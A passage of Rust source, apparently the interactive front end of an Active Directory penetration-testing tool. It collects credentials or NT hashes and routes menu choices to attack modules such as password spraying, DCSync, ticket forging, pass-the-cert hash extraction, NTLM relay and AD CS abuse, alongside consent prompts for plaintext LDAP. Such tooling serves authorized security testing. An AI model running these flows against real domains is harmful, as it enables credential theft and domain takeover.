//! Interactive mode: `adhammer` prompts for domain creds, saves session, attack menu.
//! Reuse saved session with `adhammer --old`.

use anyhow::{Context, Result};
use dialoguer::{Confirm, Input, Password};
use std::time::Instant;

use crate::session::{self, Session};
use crate::ui;
use crate::{dcshadow, poison};

use crate::attacks::abuse::{abuse, AbuseAction, AbuseArgs};
use crate::attacks::asktgt::{asktgt, AsktgtArgs};
use crate::attacks::badsuccessor::{badsuccessor, BadsuccessorArgs};
use crate::attacks::coerce::{coerce, CoerceArgs, CoercePipe};
use crate::attacks::dcsync::{dcsync, DcsyncArgs};
use crate::attacks::dns::{dns as attack_dns, DnsAction, DnsArgs as AttackDnsArgs};
use crate::attacks::esc1::{esc1, Esc1Args};
use crate::attacks::esc17::{esc17, Esc17Args};
use crate::attacks::esc4::{esc4, Esc4Args};
use crate::attacks::exec_pack::{exec_cmd, wmiexec_cmd, ExecArgs};
use crate::attacks::forge::{forge, ForgeArgs};
use crate::attacks::gmsa::{gmsa, GmsaArgs};
use crate::attacks::golden::{golden, GoldenArgs};
use crate::attacks::laps::{laps, LapsArgs};
use crate::attacks::lsa::{lsa, LsaArgs};
#[cfg(feature = "mssql")]
use crate::attacks::mssql::{mssql, MssqlArgs};
use crate::attacks::ptt::{pth, PthArgs};
use crate::attacks::rbcd::{rbcd, RbcdArgs};
use crate::attacks::relay::{relay, RelayArgs, RelayTarget};
use crate::attacks::roast::roast;
use crate::attacks::samr::{samr, SamrArgs};
use crate::attacks::scan::scan;
use crate::attacks::secretsdump::{secretsdump, SecretsdumpArgs};
use crate::attacks::shadowcred::{shadowcred, ShadowcredArgs};
use crate::attacks::silver::{silver, SilverArgs};
use crate::attacks::spray::{spray, SprayArgs};
use crate::attacks::unconstrained::unconstrained;
use crate::attacks::winrm_exec::{winrm_exec, WinrmArgs};
use crate::attacks::zerologon::{zerologon, ZerologonArgs};
use crate::enums::adcs::adcsenum;
use crate::enums::dns::{dnsenum, DnsArgs};
use crate::enums::esc_registry::{esc_registry_scan, EscArgs};
use crate::enums::net::{netenum, NetArgs};
use crate::enums::posture::{posture_scan, PostureArgs};
use crate::enums::sccm::{sccmenum, scomenum, SysCenterArgs};
use crate::enums::sessions::{sessions, SessionsArgs};

/// Default Domain-Admin group RID set embedded in forged tickets.
const DA_GROUPS: &[u32] = &[513, 512, 520, 518, 519];

enum Action {
    Scan,
    Guided,
    Roast,
    Spray,
    EnumSamr,
    EnumLsa,
    NetSweep,
    DnsEnum,
    AdcsEnum,
    EnumEsc,
    EnumPosture,
    Abuse,
    Coerce,
    Zerologon,
    Rbcd,
    Dcsync,
    Capture,
    Poison,
    Relay,
    Exec,
    Wmiexec,
    Winrm,
    Secretsdump,
    Gmsa,
    Laps,
    Esc1,
    Asktgt,
    Golden,
    Silver,
    Pth,
    EnumSessions,
    Unconstrained,
    Shadowcred,
    Esc4,
    Esc17,
    Forge,
    Badsuccessor,
    Dcshadow,
    Constrained,
    Mssql,
    AttackDns,
    EnumSccm,
    EnumScom,
    /// F1a — kerb pkinit (pass-the-cert → TGT).
    KerbPkinit,
    /// F1c — kerb u2u-nt (PKINIT → NT hash extract).
    KerbU2uNt,
    /// F6 — creds gpp-decrypt (MS14-025 cpassword → plaintext).
    GppDecrypt,
    ShowRoadmap,
    WipeSession,
    Exit,
}

/// Two-level grouped menu (ux-7). First Select picks a category; second Select
/// picks an action inside it (plus a `← Back` option to return to categories).
/// Categories are ordered by attacker workflow: Recon → Creds → Lateral →
/// Persist → Session (housekeeping).
const CATEGORIES: &[(&str, &[(&str, Action)])] = &[
    (
        "Recon — passive enumeration + safe probes",
        &[
            ("Scan — passive audit (scored checks + graph)", Action::Scan),
            (
                "Guided — scan → validate + PoC report (MD/HTML/JSON/TXT)",
                Action::Guided,
            ),
            ("Enum SAMR — list domain users", Action::EnumSamr),
            ("Enum LSA — name to SID", Action::EnumLsa),
            (
                "Enum sessions — SRVSVC NetrSessionEnum (session hunting)",
                Action::EnumSessions,
            ),
            ("Net — network sweep", Action::NetSweep),
            ("DNS — enumerate ADIDNS zones/records", Action::DnsEnum),
            (
                "AD CS — enumerate CAs + ESC8 web-enrollment check",
                Action::AdcsEnum,
            ),
            (
                "ESC (registry) — ESC6/7/10/11/12/16 over MS-RRP",
                Action::EnumEsc,
            ),
            (
                "Posture — LDAP signing / channel binding + Spooler (relay enablers)",
                Action::EnumPosture,
            ),
            (
                "Unconstrained delegation — list TRUSTED_FOR_DELEGATION hosts",
                Action::Unconstrained,
            ),
            (
                "DCShadow — enumerate accounts holding DCSync rights",
                Action::Dcshadow,
            ),
            (
                "Zerologon — CVE-2020-1472 SAFE detection (no reset)",
                Action::Zerologon,
            ),
            (
                "SCCM — enumerate CN=System Management (Management Points, site codes)",
                Action::EnumSccm,
            ),
            (
                "SCOM — enumerate CN=OperationsManager (mgmt servers, gateways)",
                Action::EnumScom,
            ),
        ],
    ),
    (
        "Creds — obtain hashes, tickets, or forged material",
        &[
            ("Roast — Kerberoast + AS-REP", Action::Roast),
            ("Spray — password spray", Action::Spray),
            ("DCSync — replicate secrets", Action::Dcsync),
            (
                "Secretsdump — local SAM hashes (reg save + C$)",
                Action::Secretsdump,
            ),
            ("gMSA — read managed password → NT hash", Action::Gmsa),
            ("LAPS — read local-admin passwords", Action::Laps),
            ("AskTGT — password → Kerberos ccache", Action::Asktgt),
            ("Golden — forge a TGT (krbtgt key)", Action::Golden),
            (
                "Silver — forge a service ticket (service key)",
                Action::Silver,
            ),
            (
                "Kerb PKINIT — cert / .pfx → TGT (pass-the-cert)",
                Action::KerbPkinit,
            ),
            (
                "Kerb U2U-NT — PKINIT then extract NT hash (PtH-ready)",
                Action::KerbU2uNt,
            ),
            (
                "GPP decrypt — MS14-025 cpassword → plaintext",
                Action::GppDecrypt,
            ),
        ],
    ),
    (
        "Lateral — active attack primitives",
        &[
            ("Abuse — LDAP write (SPN / keycred / RBCD …)", Action::Abuse),
            ("Coerce — PetitPotam / PrinterBug", Action::Coerce),
            ("Capture — NTLM listener", Action::Capture),
            ("Poison — LLMNR / NBT-NS", Action::Poison),
            ("Relay — NTLM → LDAP / AD CS / ICPR", Action::Relay),
            (
                "Pass-the-ticket — forge → Kerberos SMB → run as SYSTEM",
                Action::Pth,
            ),
            (
                "Constrained delegation — S4U2Self+S4U2Proxy via AllowedToDelegateTo",
                Action::Constrained,
            ),
            ("RBCD — impersonation chain", Action::Rbcd),
            (
                "Exec — SVCCTL command as LocalSystem (psexec)",
                Action::Exec,
            ),
            (
                "WMIexec — DCOM Win32_Process.Create (output over C$)",
                Action::Wmiexec,
            ),
            ("WinRM — run a command over WS-Man (5985)", Action::Winrm),
            ("ESC1 — AD CS cert enroll (spoofed UPN SAN)", Action::Esc1),
            (
                "ESC4 — flip a cert template's flags → ESC1-vulnerable",
                Action::Esc4,
            ),
            (
                "ESC17 — AD CS cert enroll (dNSName SAN → server-auth / TLS impersonation)",
                Action::Esc17,
            ),
            (
                "Forge (ESC12) — mint a cert from a recovered CA cert+key",
                Action::Forge,
            ),
            (
                "BadSuccessor (2025) — dMSA that succeeds a Domain Admin",
                Action::Badsuccessor,
            ),
            (
                "MSSQL — xp_cmdshell / EXECUTE AS (optional mssql feature)",
                Action::Mssql,
            ),
            (
                "ADIDNS write — add/modify/tombstone/delete A record (dry-run gated)",
                Action::AttackDns,
            ),
        ],
    ),
    (
        "Persist — implants + shadow accounts",
        &[(
            "Shadow Credentials — plant KeyCredentialLink (+ PKINIT chain)",
            Action::Shadowcred,
        )],
    ),
    (
        "Session — roadmap, wipe creds, exit",
        &[
            (
                "Show open vectors (VECTORS.md summary)",
                Action::ShowRoadmap,
            ),
            (
                "Wipe saved session (delete creds from disk)",
                Action::WipeSession,
            ),
            ("Exit", Action::Exit),
        ],
    ),
];

fn intro_enabled() -> bool {
    std::env::var("ADHAMMER_UI_INTRO").map_or(true, |v| v != "0")
}

/// Opening splash shown once per interactive run.
fn intro_sequence(_sess: &session::Session) {
    use crate::ui;
    if !intro_enabled() {
        return;
    }

    let art = [
        "   █████╗ ██████╗ ██╗  ██╗ █████╗ ███╗   ███╗███╗   ███╗███████╗██████╗ ",
        "  ██╔══██╗██╔══██╗██║  ██║██╔══██╗████╗ ████║████╗ ████║██╔════╝██╔══██╗",
        "  ███████║██║  ██║███████║███████║██╔████╔██║██╔████╔██║█████╗  ██████╔╝",
        "  ██╔══██║██║  ██║██╔══██║██╔══██║██║╚██╔╝██║██║╚██╔╝██║██╔══╝  ██╔══██╗",
        "  ██║  ██║██████╔╝██║  ██║██║  ██║██║ ╚═╝ ██║██║ ╚═╝ ██║███████╗██║  ██║",
        "  ╚═╝  ╚═╝╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═╝╚═╝     ╚═╝╚══════╝╚═╝  ╚═╝",
    ];

    eprintln!();
    for line in art {
        eprintln!("{}", ui::accent_err(line));
        ui::beat_for(ui::Pace::Fast);
    }
    ui::note("   supported findings -> validate -> export");
    ui::hold_for(ui::Pace::Important);
}

/// Compact banner shown above the interactive menu after the intro splash.
fn banner(sess: &session::Session, verbose_auto_forced: bool) {
    use crate::ui;
    eprintln!();
    eprintln!(
        "  {} {}  {} {}  {} {}  {} {}",
        ui::sticker("ADHAMMER", ui::Tone::Accent),
        ui::accent_err(env!("CARGO_PKG_VERSION")),
        ui::sticker("DOMAIN", ui::Tone::Dim),
        ui::green_err(&sess.domain),
        ui::sticker("DC", ui::Tone::Dim),
        ui::green_err(&sess.dc),
        ui::sticker("USER", ui::Tone::Dim),
        ui::green_err(&sess.username),
    );
    ui::note("  Auto = scan -> validate -> export    Single attack = brief -> run -> proof");
    // WS-1.4.7-P2-E: honest verbosity tip. Prior text ("wire trace on by default") lied
    // twice — it claimed wire-layer trace but adhammer's dcerpc / smb2-client / ntlmssp
    // deps carry ~zero tracing calls today, so at any -v level the actual output is
    // sparse (a handful of INFO narrations + a few WARN lines). And it printed even
    // when the user passed --quiet-interactive, which was the opposite state. Now:
    // only render when the auto-force actually fired, and describe what fires.
    if verbose_auto_forced {
        ui::note("  tip: verbose narration on (--quiet-interactive to silence)");
    }
}

pub async fn run(use_old: bool, no_save: bool, verbose_auto_forced: bool) -> Result<()> {
    // WS-UX-FRONTDOOR (1.5.1): no-cred first touch. A cold newcomer must be able to run
    // black-box recon WITHOUT being forced through the credential wizard — that is the
    // 1.5.0 headline surface. Offer the goal up front (only on a cold start; a saved
    // session or `--old` goes straight to the authenticated flow as before).
    if !use_old && !session::exists() {
        let goal = prompt_select(
            "What do you want to do?",
            &[
                "Recon — black-box discovery, NO credentials (DNS → DC fingerprint → anon SMB)",
                "Authenticated — enter credentials, then scan / chain attacks",
                "Pass-the-Cert — I have a .key.pem (+ optional .crt) → TGT / NT hash",
            ],
            0,
        )
        .context("goal cancelled")?;
        if goal == 0 {
            return recon_wizard().await;
        }
        if goal == 2 {
            return ptc_wizard().await;
        }
    }

    let reuse = use_old
        || (session::exists()
            && prompt_confirm(
                "Saved session found — reuse it? (No = enter new credentials)",
                true,
            )?);
    let sess = if reuse {
        session::load()?
    } else {
        let s = setup_wizard()?;
        if no_save {
            ui::info("--no-save: session (creds) will NOT be written to disk");
        } else {
            save_session_for_interactive(&s)?;
        }
        s
    };

    intro_sequence(&sess);

    'outer: loop {
        banner(&sess, verbose_auto_forced);

        // Front door: two modes + session. Auto is the default (just press Enter).
        let mode = prompt_select(
            "Mode",
            &[
                "Auto — scan, then chain impact on the findings you pick",
                "Single attack — pick one technique (grouped)",
                "Session — open vectors / wipe creds / exit",
            ],
            0,
        )
        .context("mode cancelled")?;

        match mode {
            // AUTO: guided scan → findings list → pick which to impact → chain + PoC report.
            0 => {
                // WS-1.4.7-P2-C: dedupe error display. run_action_with_brief() already
                // renders a full failure card (checklist.mark_current_failed + outcome
                // header + field_err("reason", ...) + diagnose_connection_error + hint).
                // Re-emitting `ui::bad(e)` here painted the same message a THIRD time,
                // making one connection-refused look like a wall of red. Drop the error
                // — the inner render is the authoritative surface.
                let _ = run_action_with_brief(&Action::Guided, &sess).await;
            }
            // SINGLE ATTACK: pick an attack category, then a technique (Session category excluded).
            1 => {
                let attack_cats = &CATEGORIES[..CATEGORIES.len() - 1];
                let mut cat_labels: Vec<String> =
                    attack_cats.iter().map(|(l, _)| (*l).to_string()).collect();
                cat_labels.push("← Back".to_string());
                let ci = prompt_select("Category", &cat_labels, 0).context("category cancelled")?;
                if ci == attack_cats.len() {
                    continue 'outer; // Back
                }

                let actions = attack_cats[ci].1;
                let mut action_labels: Vec<String> =
                    actions.iter().map(|(l, _)| (*l).to_string()).collect();
                action_labels.push("← Back".to_string());
                let ai = prompt_select(attack_cats[ci].0, &action_labels, 0)
                    .context("action cancelled")?;
                if ai == actions.len() {
                    continue 'outer; // Back
                }
                // WS-1.4.7-P2-C: dedupe. See guided-branch comment above — the inner
                // render is authoritative; the outer `ui::bad(e)` was a third print.
                let _ = run_action_with_brief(&actions[ai].1, &sess).await;
            }
            // SESSION: open vectors / wipe creds / exit (the last category).
            _ => {
                let sess_actions = CATEGORIES[CATEGORIES.len() - 1].1;
                let labels: Vec<String> =
                    sess_actions.iter().map(|(l, _)| (*l).to_string()).collect();
                let si = prompt_select("Session", &labels, labels.len() - 1)
                    .context("session cancelled")?;
                match &sess_actions[si].1 {
                    Action::Exit => break,
                    Action::ShowRoadmap => print_roadmap_summary(),
                    Action::WipeSession => {
                        if prompt_confirm(
                            "Really wipe the saved session? (deletes your creds from disk)",
                            false,
                        )
                        .unwrap_or(false)
                        {
                            session::wipe().ok();
                        } else {
                            crate::ui::info("kept — session not wiped");
                        }
                    }
                    _ => {}
                }
            }
        }
    }

    Ok(())
}

/// WS-UX-FRONTDOOR (1.5.1): the no-credential recon path. Collects a domain + one
/// authorized target (DC IP / CIDR / hostname) + optional anon-SMB depth, then routes to
/// the black-box discovery flow. No user/password is ever requested or sent.
async fn recon_wizard() -> Result<()> {
    crate::ui::header_err("ADhammer recon — no credentials");
    crate::ui::note(
        "Black-box first touch: DNS SRV discovery → per-DC fingerprint → anonymous SMB posture.",
    );
    crate::ui::note(
        "Nothing authenticated is sent. Controls: Enter=default  y=yes  n=no  Ctrl+C=cancel",
    );

    let domain: String = Input::new()
        .with_prompt("Target AD domain (DNS, e.g. corp.local)")
        .default("corp.local".to_string())
        .interact_text()
        .context("domain prompt")?;
    let target: String = Input::new()
        .with_prompt(
            "Authorized target you may probe — a DC IP, CIDR, or hostname (e.g. 10.0.0.10)",
        )
        .interact_text()
        .context("target prompt")?;
    let dns: String = Input::new()
        .with_prompt("DNS server for SRV lookups (blank = system resolver)")
        .allow_empty(true)
        .interact_text()
        .context("dns prompt")?;
    let deep = prompt_confirm(
        "Also run the anonymous SMB posture on discovered DCs? (null-session share/session enum)",
        true,
    )
    .unwrap_or(true);

    let mut args = crate::blackbox::RunArgs {
        domains: vec![domain.trim().to_string()],
        ranges: Vec::new(),
        hosts: Vec::new(),
        hostnames: Vec::new(),
        excludes: Vec::new(),
        dns_servers: Vec::new(),
        web: false,
        web_timeout: 5,
        deep,
        json: false,
    };
    let t = target.trim();
    if t.contains('/') {
        args.ranges.push(t.to_string()); // CIDR — blackbox validates it
    } else if let Ok(ip) = t.parse::<std::net::IpAddr>() {
        args.hosts.push(ip);
    } else {
        args.hostnames.push(t.to_string());
    }
    let dnst = dns.trim();
    if !dnst.is_empty() {
        if let Ok(ip) = dnst.parse::<std::net::IpAddr>() {
            args.dns_servers.push(ip);
        } else {
            crate::ui::warn("DNS server must be an IP — ignoring, using the system resolver");
        }
    }

    crate::blackbox::run(args).await
}

/// WS-UX-FRONTDOOR-PTC (1.5.1): pass-the-cert wizard. Walks the operator from
/// a `.key.pem` (+ optional `.crt`) — or a `.pfx` which we point at `openssl` —
/// through `kerb pkinit` (F1a) → TGT ccache → optional `kerb u2u-nt` chain to
/// pull the NT hash for PtH into `attack ptt` / `attack dcsync`.
async fn ptc_wizard() -> Result<()> {
    crate::ui::header_err("ADhammer pass-the-cert");
    crate::ui::note(
        "PKINIT chain: private key (+ optional CA-issued cert) → TGT → (optional) NT hash.",
    );
    crate::ui::note(
        "Sources: `shadowcred --add` (self-signed, key-trust) OR `esc1` (CA-issued, cert-based).",
    );

    let key_path: String = Input::new()
        .with_prompt(
            "Private key file — PKCS#8 PEM (`.key.pem`) OR PKCS#12 bundle (`.pfx` / `.p12`)",
        )
        .interact_text()
        .context("key prompt")?;
    let key_path = key_path.trim().to_string();
    let low = key_path.to_ascii_lowercase();
    let is_pfx = low.ends_with(".pfx") || low.ends_with(".p12");

    let (pfx_input, key_input, cert_input, pfx_password) = if is_pfx {
        // Bundle path — cert lives inside; ask only for the bundle password.
        let pw: String = Password::new()
            .with_prompt("PFX/P12 password (blank = unencrypted)")
            .allow_empty_password(true)
            .interact()
            .context("pfx password prompt")?;
        (
            Some(key_path.clone()),
            None,
            String::new(),
            // Interactive input is literal by contract — bypass the `From<String>`
            // `@file:`/`env:` expansion path (that's for CLI-flag composition, not
            // for an operator typing at a live rpassword prompt).
            adhammer_core::SecretString::new(pw),
        )
    } else {
        let cert_path: String = Input::new()
            .with_prompt(
                "Certificate file (blank = self-signed key-trust PKINIT / Shadow-Credentials)",
            )
            .allow_empty(true)
            .interact_text()
            .context("cert prompt")?;
        (
            None,
            Some(key_path.clone()),
            cert_path.trim().to_string(),
            adhammer_core::SecretString::default(),
        )
    };
    let cert_path = cert_input;

    let user: String = Input::new()
        .with_prompt("Principal to authenticate as (SAM, no realm)")
        .default("Administrator".to_string())
        .interact_text()
        .context("user prompt")?;
    let realm: String = Input::new()
        .with_prompt("Kerberos realm (e.g. CORP.LOCAL)")
        .interact_text()
        .context("realm prompt")?;
    let kdc: String = Input::new()
        .with_prompt("KDC host or IP (host[:port])")
        .interact_text()
        .context("kdc prompt")?;
    let out: String = Input::new()
        .with_prompt("Output ccache path")
        .default(format!("{}.ccache", user.trim()))
        .interact_text()
        .context("out prompt")?;

    let want_unpac = prompt_confirm(
        "After PKINIT, also extract the NT hash from PAC_CREDENTIAL_INFO (kerb u2u-nt)?",
        true,
    )
    .unwrap_or(true);

    // F1a — kerb pkinit.
    crate::attacks::kerb::pkinit(crate::attacks::kerb::PkinitArgs {
        key: key_input.clone(),
        cert: if cert_path.is_empty() {
            None
        } else {
            Some(cert_path.clone())
        },
        pfx: pfx_input.clone(),
        pfx_password: pfx_password.clone(),
        user: user.trim().to_string(),
        realm: realm.trim().to_string(),
        kdc: kdc.trim().to_string(),
        out: Some(out.clone()),
    })
    .await?;

    if want_unpac {
        // F1c alias uses attack unpac's PEM-oriented args. When the operator
        // supplied a PFX, extract once more (cheap — small file) so the u2u-nt
        // chain has the same PEM+DER pair to feed pkinit_with_cert.
        let (u_key_path, u_cert_path) = if let Some(pfx_p) = pfx_input.as_deref() {
            let (pem_body, cert_der) = crate::attacks::kerb::decode_pfx_bundle_for_reuse(
                pfx_p,
                pfx_password.expose_secret(),
            )?;
            let user_slug = user.trim().to_string();
            let key_scratch = std::env::temp_dir().join(format!("adhammer-{user_slug}.key.pem"));
            let cert_scratch = std::env::temp_dir().join(format!("adhammer-{user_slug}.crt"));
            adhammer_core::write_secret_artifact(
                &key_scratch,
                adhammer_core::SecretArtifact::PrivateKey,
                pem_body.as_bytes(),
            )?;
            std::fs::write(&cert_scratch, &cert_der)
                .with_context(|| format!("write scratch cert to {}", cert_scratch.display()))?;
            (
                key_scratch.to_string_lossy().to_string(),
                Some(cert_scratch.to_string_lossy().to_string()),
            )
        } else {
            (
                key_input.clone().unwrap_or_default(),
                if cert_path.is_empty() {
                    None
                } else {
                    Some(cert_path.clone())
                },
            )
        };
        crate::attacks::unpac::unpac(crate::attacks::unpac::UnpacArgs {
            kdc: kdc.trim().to_string(),
            realm: realm.trim().to_string(),
            user: user.trim().to_string(),
            key: u_key_path,
            cert: u_cert_path,
        })
        .await?;
    }

    crate::ui::ok(
        "PTC chain complete — TGT is in the ccache, PtH-ready NT hash is above (if requested).",
    );
    Ok(())
}

fn setup_wizard() -> Result<Session> {
    crate::ui::header_err("ADhammer setup");
    crate::ui::note("Enter the engagement target (saved for `adhammer --old`).");
    crate::ui::note("Controls: Enter=default  y=yes  n=no  Ctrl+C=cancel");

    // 1. user  2. password | NT hash  3. domain  4. domain-controller IP  5. TLS.
    let username: String = Input::new()
        .with_prompt("User (test account / bind identity)")
        .default("administrator".to_string())
        .interact_text()
        .context("username prompt")?;
    // Accept the common `DOMAIN/user` typo: AD principals are `DOMAIN\user` (NETBIOS) or
    // `user@domain` (UPN); a forward slash is never valid in a sAMAccountName, so normalize it
    // to a backslash rather than letting the bind fail with a confusing `data 52e`.
    let username = username.trim().replace('/', "\\");

    let auth = prompt_select(
        "Authenticate with",
        &["Password", "NT hash (pass-the-hash)"],
        0,
    )
    .context("auth prompt")?;
    let (password, nt_hash) = if auth == 0 {
        (prompt_password("Password")?, None)
    } else {
        // WS-1.4.7-P1-A: NT hash is a password-equivalent secret — MUST be hidden. Prior
        // `Input::new().interact_text()` echoed the hash to the terminal, leaving it in
        // scrollback / tmux history / SSH logs. WS-1.4.7-P2-A: also enforce hex-alphabet
        // (32 chars of `ZZZ...Z` used to pass the length-only check and produce a bind
        // that failed downstream with a confusing error rather than at the prompt).
        let h: String = Password::new()
            .with_prompt("NT hash (32 hex)")
            .validate_with(|s: &String| -> Result<(), String> {
                let t = s.trim();
                if t.len() != 32 {
                    return Err(format!("expected 32 hex chars, got {}", t.len()));
                }
                if !t.chars().all(|c| c.is_ascii_hexdigit()) {
                    return Err("must contain only hex characters [0-9a-fA-F]".into());
                }
                Ok(())
            })
            .interact()?;
        // A blank password is kept so Kerberos/DCSync actions can report they need one.
        (String::new(), Some(h.trim().to_string()))
    };

    let domain: String = Input::new()
        .with_prompt("Domain (DNS, e.g. corp.local)")
        .default("corp.local".to_string())
        .interact_text()
        .context("domain prompt")?;

    let dc: String = Input::new()
        .with_prompt("Domain controller IP (or hostname)")
        .interact_text()
        .context("dc prompt")?;

    let insecure = prompt_confirm("Skip LDAPS certificate verification (lab DC)?", true)
        .context("insecure prompt")?;

    // Probe LDAPS (636) reachability, fall back to plain LDAP (389) when the DC has no
    // TLS certificate or the handshake is refused. Common on Server 2019/2022 lab DCs
    // that were built without an ADCS role — those refuse 636 with `Connection reset by
    // peer` mid-handshake, so any interactive path hardcoded to `ldaps://<dc>:636` dies
    // before the first bind. CLI callers who pass `--url ldap://<dc>:389 --insecure`
    // sidestep this; the wizard now does the same automatically.
    let dc_clean = dc.trim().to_string();
    // WS-1.4.7-P1-B: automatic plaintext-LDAP downgrade is a SILENT-plaintext-password
    // vulnerability. Prior behavior: if LDAPS:636 was unreachable, the wizard just
    // warn()'d and quietly stored `ldap://<dc>:389` — the collector then did a simple
    // bind, sending the user's password in cleartext without any explicit consent.
    // Now: any downgrade requires an explicit y-prompt that defaults to NO and refuses
    // to proceed otherwise, so plaintext-over-the-wire is always an opt-in decision.
    let (ldap_url_override, allow_plaintext_ldap) = match probe_ldap_scheme(&dc_clean) {
        Some(ldap_url) => {
            crate::ui::warn(&format!(
                "LDAPS (636) unreachable on {dc_clean}. The plain-LDAP fallback on port 389 sends \
                 your bind password OVER THE NETWORK IN THE CLEAR — any local listener \
                 (mitm6 / responder / a passive sniffer on the same segment) can capture it. \
                 Lab DCs without ADCS commonly land here; production or shared segments \
                 usually should not.",
            ));
            if !prompt_confirm(
                "Proceed with PLAINTEXT LDAP on 389 (password sent unencrypted)?",
                false,
            )
            .context("plaintext-LDAP consent prompt")?
            {
                anyhow::bail!(
                    "refused plaintext LDAP fallback — install an ADCS role on {dc_clean} \
                     (or point --url at an LDAPS-capable DC) then re-run",
                );
            }
            // 1.5.3 wizard bug G-2: propagate the plaintext consent into every action the
            // session drives. Without this, the collector's bind path refused despite the yes.
            (Some(ldap_url), true)
        }
        None => (None, false),
    };

    Ok(Session {
        domain: domain.trim().to_string(),
        dc: dc_clean,
        username: username.trim().to_string(),
        password: adhammer_core::Redacted::new(password.into()),
        nt_hash: nt_hash.map(|value| adhammer_core::Redacted::new(value.into())),
        insecure,
        ldap_url_override,
        allow_plaintext_ldap,
    })
}

/// Probe `ldaps://<dc>:636`; return `Some("ldap://<dc>:389")` when TCP 636 is unreachable
/// (port closed / firewalled / no listener). Returns `None` when 636 accepts TCP — the actual
/// TLS handshake happens later inside the collector with the real ClientConfig (respecting the
/// user's `--insecure` answer).
///
/// 1.5.3 wizard bug G-1: the prior implementation sent a truncated 10-byte TLS ClientHello and
/// asked the server for a byte back. Any DC with a strict Schannel policy closed the connection
/// on the malformed record and got flagged "LDAPS unreachable" — steering the operator into the
/// plaintext fallback even though `adhammer scan --url ldaps://<dc>:636 --insecure` succeeds.
/// A plain TCP connect matches what `doctor` does for the same port and cannot false-positive.
fn probe_ldap_scheme(dc: &str) -> Option<String> {
    use std::net::TcpStream;
    use std::time::Duration;
    let addr = format!("{dc}:636");
    let deadline = Duration::from_secs(3);
    let sock = addr.parse().ok().or_else(|| {
        // hostnames: resolve then connect
        std::net::ToSocketAddrs::to_socket_addrs(&addr)
            .ok()
            .and_then(|mut it| it.next())
    })?;
    match TcpStream::connect_timeout(&sock, deadline) {
        Ok(_) => None, // 636 accepts TCP — let the collector's real TLS handshake decide
        Err(_) => Some(format!("ldap://{dc}:389")),
    }
}

/// The session's zeroizing NT hash for pass-the-hash-capable actions.
fn sess_hash(s: &Session) -> Option<adhammer_core::SecretString> {
    s.nt_hash.as_ref().map(|h| h.expose().clone())
}

fn save_session_for_interactive(sess: &Session) -> Result<()> {
    if !session::would_save_cleartext() {
        session::save(sess)?;
        return Ok(());
    }

    crate::ui::outcome(
        crate::ui::OutcomeKind::Blocked,
        "session encryption unavailable on this OS",
    );
    crate::ui::note("Choose how to continue on this lab host.");
    let choice = prompt_select(
        "Session save",
        &[
            "Save unencrypted for this lab",
            "Continue without saving",
            "Cancel setup",
        ],
        1,
    )?;
    match choice {
        0 => session::save_allow_cleartext(sess)?,
        1 => crate::ui::outcome(
            crate::ui::OutcomeKind::Skipped,
            "continuing without a saved session (`--old` will not work later)",
        ),
        _ => anyhow::bail!("setup cancelled before saving the session"),
    }
    Ok(())
}

async fn dispatch(action: &Action, s: &Session) -> Result<()> {
    match action {
        Action::Scan => scan(s.scan_args()).await,
        Action::Guided => {
            // Impact is a per-finding y/n prompt inside `guided()` now (not an up-front
            // choice) — so the operator sees each finding and decides whether they want
            // its attack-chain narrative before moving on.
            crate::guided::guided(crate::guided::GuidedArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: s.insecure,
                host: Some(s.dc.clone()),
                domain: Some(s.netbios()),
                realm: Some(s.realm()),
                kdc: Some(s.dc.clone()),
                out: "adhammer-pentest-report.md".into(),
                yes: false,
                no_impact: false,
                // 1.5.3 wizard bug G-2: propagate setup's plaintext-LDAP consent.
                allow_plaintext_ldap: s.allow_plaintext_ldap,
            })
            .await
        }
        Action::Roast => roast(s.scan_args()).await,
        Action::Spray => {
            let users: String = Input::new()
                .with_prompt("Users (@file or comma-separated)")
                .default("@users.txt".to_string())
                .interact_text()?;
            let password = adhammer_core::SecretString::new(
                Password::new()
                    .with_prompt("Password to spray")
                    .interact()
                    .or_else(|_| prompt_password("Password to spray"))?,
            );
            spray(SprayArgs {
                kdc: s.dc.clone(),
                realm: s.realm(),
                users,
                password,
                lockout_threshold: 0,
                lockout_window: 300,
            })
            .await
        }
        Action::EnumSamr => {
            samr(SamrArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                nt_hash: sess_hash(s),
            })
            .await
        }
        Action::EnumLsa => {
            let name: String = Input::new()
                .with_prompt("Account name to resolve")
                .default("Administrator".to_string())
                .interact_text()?;
            lsa(LsaArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                nt_hash: sess_hash(s),
                name,
            })
            .await
        }
        Action::NetSweep => {
            // Default to the DC's own /24 — accepting a hardcoded 10.0.0.0/24 on a real
            // engagement just sweeps an empty range and looks broken.
            let default_targets =
                s.dc.parse::<std::net::Ipv4Addr>()
                    .map(|ip| {
                        let o = ip.octets();
                        format!("{}.{}.{}.0/24", o[0], o[1], o[2])
                    })
                    .unwrap_or_else(|_| "10.0.0.0/24".to_string());
            let targets: String = Input::new()
                .with_prompt("Targets (CIDR, comma-list, or @file)")
                .default(default_targets.clone())
                .interact_text()?;
            let deep = Confirm::new()
                .with_prompt(
                    "Deep checks (FTP·SMTP·DNS/AXFR·NFS·rsync·SNMP·RPC/EPM·WinRM·VNC·Redis)?",
                )
                .default(false)
                .interact()?;
            let zone = if deep {
                let z: String = Input::new()
                    .with_prompt(format!("DNS zone for AXFR (blank to skip; e.g. {})", s.domain))
                    .allow_empty(true)
                    .interact_text()?;
                (!z.trim().is_empty()).then(|| z.trim().to_string())
            } else {
                None
            };
            netenum(NetArgs {
                targets,
                concurrency: 256,
                deep,
                zone,
                community: "public,private".to_string(),
            })
            .await
        }
        Action::DnsEnum => {
            dnsenum(DnsArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: s.insecure,
            })
            .await
        }
        Action::EnumSccm => {
            sccmenum(SysCenterArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: s.insecure,
            })
            .await
        }
        Action::EnumScom => {
            scomenum(SysCenterArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: s.insecure,
            })
            .await
        }
